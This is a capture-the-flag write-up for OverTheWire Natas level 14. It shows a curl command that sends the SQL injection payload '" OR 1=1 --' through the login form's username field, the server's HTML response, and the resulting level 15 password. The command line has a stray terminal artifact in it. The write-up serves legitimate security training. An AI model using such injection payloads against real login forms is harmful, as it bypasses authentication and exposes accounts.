# How to solve
Looking at the source code, we will need to perform a *SQL Injection* using the username and password inputs to return 1+ rows and get access to the natas15 password
# Commands used
First we need to perform the *SQL Injection*, inserting a OR clause that is always true, in other words, returning all rows from users table:

``` shell
./scripts/post_curl_script.sh 14 A0xXu2x9FW8rb8OSQ4ei6n5V│~
BbLUz8h8 "username=\" OR 1=1 --&password=\"&submit=Submit"
```

and the output is:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas14", "pass": "A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8" };</script></head>
<body>
<h1>natas14</h1>
<div id="content">
Successful login! The password for natas15 is GB6USCJYJjwLyYhZUNkE1NwDueiTow6g<br><div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```
# Password for the next level
GB6USCJYJjwLyYhZUNkE1NwDueiTow6g
